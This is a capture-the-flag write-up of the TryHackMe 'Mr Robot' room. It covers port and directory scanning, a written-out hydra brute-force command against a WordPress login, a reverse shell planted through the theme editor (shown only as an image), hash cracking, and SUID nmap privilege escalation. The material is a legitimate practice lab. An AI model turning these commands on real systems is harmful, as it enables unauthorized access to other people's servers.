# TryHackMe - Mr Robot CTF
This write up is my solution to the TryHackMe room [Mr Robot CTF](https://tryhackme.com/room/mrrobot). The flags themselves are redacted or not included.

## Enumeration

I started with rustscan on the target IP:

```
root@ip-10-113-125-216:~# rustscan -a 10.113.180.218
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
RustScan: allowing you to send UDP packets into the void 1200x faster than NMAP

[~] The config file is expected to be at "/root/.rustscan.toml"
[~] File limit higher than batch size. Can increase speed by increasing batch size '-b 65435'.
Open 10.113.180.218:22
Open 10.113.180.218:80
Open 10.113.180.218:443
[~] Starting Script(s)
[~] Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-28 18:53 UTC
Initiating Ping Scan at 18:53
Scanning 10.113.180.218 [4 ports]
Completed Ping Scan at 18:53, 0.01s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 18:53
Completed Parallel DNS resolution of 1 host. at 18:53, 0.00s elapsed
DNS resolution of 1 IPs took 0.00s. Mode: Async [#: 1, OK: 1, NX: 0, DR: 0, SF: 0, TR: 1, CN: 0]
Initiating SYN Stealth Scan at 18:53
Scanning ip-10-113-180-218.eu-central-1.compute.internal (10.113.180.218) [3 ports]
Discovered open port 22/tcp on 10.113.180.218
Discovered open port 443/tcp on 10.113.180.218
Discovered open port 80/tcp on 10.113.180.218
Completed SYN Stealth Scan at 18:53, 0.01s elapsed (3 total ports)
Nmap scan report for ip-10-113-180-218.eu-central-1.compute.internal (10.113.180.218)
Host is up, received syn-ack ttl 64 (0.00026s latency).
Scanned at 2026-12-28 18:53:42 UTC for 0s

PORT    STATE SERVICE REASON
22/tcp  open  ssh     syn-ack ttl 64
80/tcp  open  http    syn-ack ttl 64
443/tcp open  https   syn-ack ttl 64

Read data files from: /usr/bin/../share/nmap
Nmap done: 1 IP address (1 host up) scanned in 0.22 seconds
           Raw packets sent: 7 (284B) | Rcvd: 4 (176B)
```

The main site does not seem to be an attack vector but a distraction. I even tried receiving the email that it was talking about on my burner email address but of course that function did not work (but I had to try). I did a gobuster scan:

```
root@ip-10-113-125-216:~# gobuster dir -u http://10.113.180.218 -w /usr/share/wordlists/dirb/common.txt -x php,html,txt,log,bak
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.113.180.218
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Extensions:              php,html,txt,log,bak
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.html                (Status: 403) [Size: 214]
/.hta                 (Status: 403) [Size: 213]
/.hta.php             (Status: 403) [Size: 217]
/.hta.html            (Status: 403) [Size: 218]
/.hta.txt             (Status: 403) [Size: 217]
/.hta.log             (Status: 403) [Size: 217]
/.hta.bak             (Status: 403) [Size: 217]
/.htaccess            (Status: 403) [Size: 218]
/.htaccess.log        (Status: 403) [Size: 222]
/.htaccess.bak        (Status: 403) [Size: 222]
/.htaccess.php        (Status: 403) [Size: 222]
/.htaccess.html       (Status: 403) [Size: 223]
/.htaccess.txt        (Status: 403) [Size: 222]
/.htpasswd            (Status: 403) [Size: 218]
/.htpasswd.php        (Status: 403) [Size: 222]
/.htpasswd.html       (Status: 403) [Size: 223]
/.htpasswd.txt        (Status: 403) [Size: 222]
/.htpasswd.log        (Status: 403) [Size: 222]
/.htpasswd.bak        (Status: 403) [Size: 222]
/0                    (Status: 301) [Size: 0] [--> http://10.113.180.218/0/]
/admin                (Status: 301) [Size: 236] [--> http://10.113.180.218/admin/]
/atom                 (Status: 301) [Size: 0] [--> http://10.113.180.218/feed/atom/]
/audio                (Status: 301) [Size: 236] [--> http://10.113.180.218/audio/]
/blog                 (Status: 301) [Size: 235] [--> http://10.113.180.218/blog/]
/cgi-bin/.html        (Status: 403) [Size: 222]
/css                  (Status: 301) [Size: 234] [--> http://10.113.180.218/css/]
/dashboard            (Status: 302) [Size: 0] [--> http://10.113.180.218/wp-admin/]
/favicon.ico          (Status: 200) [Size: 0]
/feed                 (Status: 301) [Size: 0] [--> http://10.113.180.218/feed/]
/image                (Status: 301) [Size: 0] [--> http://10.113.180.218/image/]
/Image                (Status: 301) [Size: 0] [--> http://10.113.180.218/Image/]
/images               (Status: 301) [Size: 237] [--> http://10.113.180.218/images/]
/index.html           (Status: 200) [Size: 1188]
/index.php            (Status: 301) [Size: 0] [--> http://10.113.180.218/]
/index.html           (Status: 200) [Size: 1188]
/index.php            (Status: 301) [Size: 0] [--> http://10.113.180.218/]
/intro                (Status: 200) [Size: 516314]
/js                   (Status: 301) [Size: 233] [--> http://10.113.180.218/js/]
/license              (Status: 200) [Size: 309]
/license.txt          (Status: 200) [Size: 309]
/login                (Status: 302) [Size: 0] [--> http://10.113.180.218/wp-login.php]
/page1                (Status: 301) [Size: 0] [--> http://10.113.180.218/]
/phpmyadmin           (Status: 403) [Size: 94]
/rdf                  (Status: 301) [Size: 0] [--> http://10.113.180.218/feed/rdf/]
/readme               (Status: 200) [Size: 64]
/readme.html          (Status: 200) [Size: 64]
/robots               (Status: 200) [Size: 41]
/robots.txt           (Status: 200) [Size: 41]
/robots.txt           (Status: 200) [Size: 41]
/rss                  (Status: 301) [Size: 0] [--> http://10.113.180.218/feed/]
/rss2                 (Status: 301) [Size: 0] [--> http://10.113.180.218/feed/]
/sitemap              (Status: 200) [Size: 0]
/sitemap.xml          (Status: 200) [Size: 0]
/video                (Status: 301) [Size: 236] [--> http://10.113.180.218/video/]
/wp-admin             (Status: 301) [Size: 239] [--> http://10.113.180.218/wp-admin/]
/wp-app.php           (Status: 403) [Size: 0]
/wp-atom.php          (Status: 301) [Size: 0] [--> http://10.113.180.218/feed/atom/]
/wp-commentsrss2.php  (Status: 301) [Size: 0] [--> http://10.113.180.218/comments/feed/]
/wp-config            (Status: 200) [Size: 0]
/wp-config.php        (Status: 200) [Size: 0]
/wp-content           (Status: 301) [Size: 241] [--> http://10.113.180.218/wp-content/]
/wp-cron              (Status: 200) [Size: 0]
/wp-cron.php          (Status: 200) [Size: 0]
/wp-feed.php          (Status: 301) [Size: 0] [--> http://10.113.180.218/feed/]
/wp-includes          (Status: 301) [Size: 242] [--> http://10.113.180.218/wp-includes/]
/wp-links-opml        (Status: 200) [Size: 227]
/wp-links-opml.php    (Status: 200) [Size: 227]
/wp-load.php          (Status: 200) [Size: 0]
/wp-load              (Status: 200) [Size: 0]
/wp-login             (Status: 200) [Size: 2678]
/wp-login.php         (Status: 200) [Size: 2678]
/wp-mail              (Status: 500) [Size: 3074]
/wp-mail.php          (Status: 500) [Size: 3025]
/wp-rdf.php           (Status: 301) [Size: 0] [--> http://10.113.180.218/feed/rdf/]
/wp-register.php      (Status: 301) [Size: 0] [--> http://10.113.180.218/wp-login.php?action=register]
/wp-rss.php           (Status: 301) [Size: 0] [--> http://10.113.180.218/feed/]
/wp-rss2.php          (Status: 301) [Size: 0] [--> http://10.113.180.218/feed/]
/wp-settings          (Status: 500) [Size: 0]
/wp-settings.php      (Status: 500) [Size: 0]
/wp-signup            (Status: 302) [Size: 0] [--> http://10.113.180.218/wp-login.php?action=register]
/wp-signup.php        (Status: 302) [Size: 0] [--> http://10.113.180.218/wp-login.php?action=register]
/xmlrpc.php           (Status: 405) [Size: 42]
/xmlrpc               (Status: 405) [Size: 42]
/xmlrpc.php           (Status: 405) [Size: 42]
Progress: 27684 / 27690 (99.98%)
===============================================================
Finished
===============================================================
```
 
As you can see it revealed a lot, access for a lot of it was forbidden, but of course not for robots.txt.

```
User-agent: *
fsocity.dic
key-1-of-3.txt
```

We got our first key and a wordlist. The hint said something about this wordlist being too long so I deleted potential duplicates and it worked so we got a smaller wordlist.
```
sort -u dict > dict_un.txt
```

## WordPress login page

What was also revealed in the gobuster scan was `/wp-admin/` which is a login page for WordPress. I noticed that this login page is informing us when the username is wrong, so therefore it was highly possible that we should try enumerate it.

![wplogin](images/login.png)

```
root@ip-10-113-125-216:/home/ubuntu# hydra -L dict_un.txt -p admin 10.113.180.218 \
  http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In&testcookie=1:F=Invalid username"
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-28 19:49:15
[DATA] max 16 tasks per 1 server, overall 16 tasks, 11452 login tries (l:11452/p:1), ~716 tries per task
[DATA] attacking http-post-form://10.113.180.218:80/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In&testcookie=1:F=Invalid username
[STATUS] 2379.00 tries/min, 2379 tries in 00:01h, 9073 to do in 00:04h, 16 active
[80][http-post-form] host: 10.113.180.218   login: ELLIOT   password: admin
[80][http-post-form] host: 10.113.180.218   login: Elliot   password: admin
```

Now having the username we do the same for password using our `dict_un.txt`. After getting the password we are logged in as Elliot Alderson. We have administrator privileges on this blog so that leaves us in a magnificent position.

## Site, shell and privelege escalation

We can browse the site and discover that in Apperance -> Editor we can edit PHP files. I choose 404.php that displays after one types nonexistent page. I replaced the whole page with reverse shell payload and started a netcat listener in my AttackBox.

![payload](images/payload.png)

We receive shell as a daemon and after a second of browsing we can find a file named 'password.raw-md5'. There is a username and a hash. I used Crackstation and it worked.
After logging via ssh we are now able to read the second key.

I tried typing `sudo -l` but this user is not in the sudoers file. Then I decided to search for SUID binaries with `find / -perm -4000 -type f 2>/dev/null` and found nmap. I received root shell using payload from [GTFOBins](https://gtfobins.org/) and soon got the third key.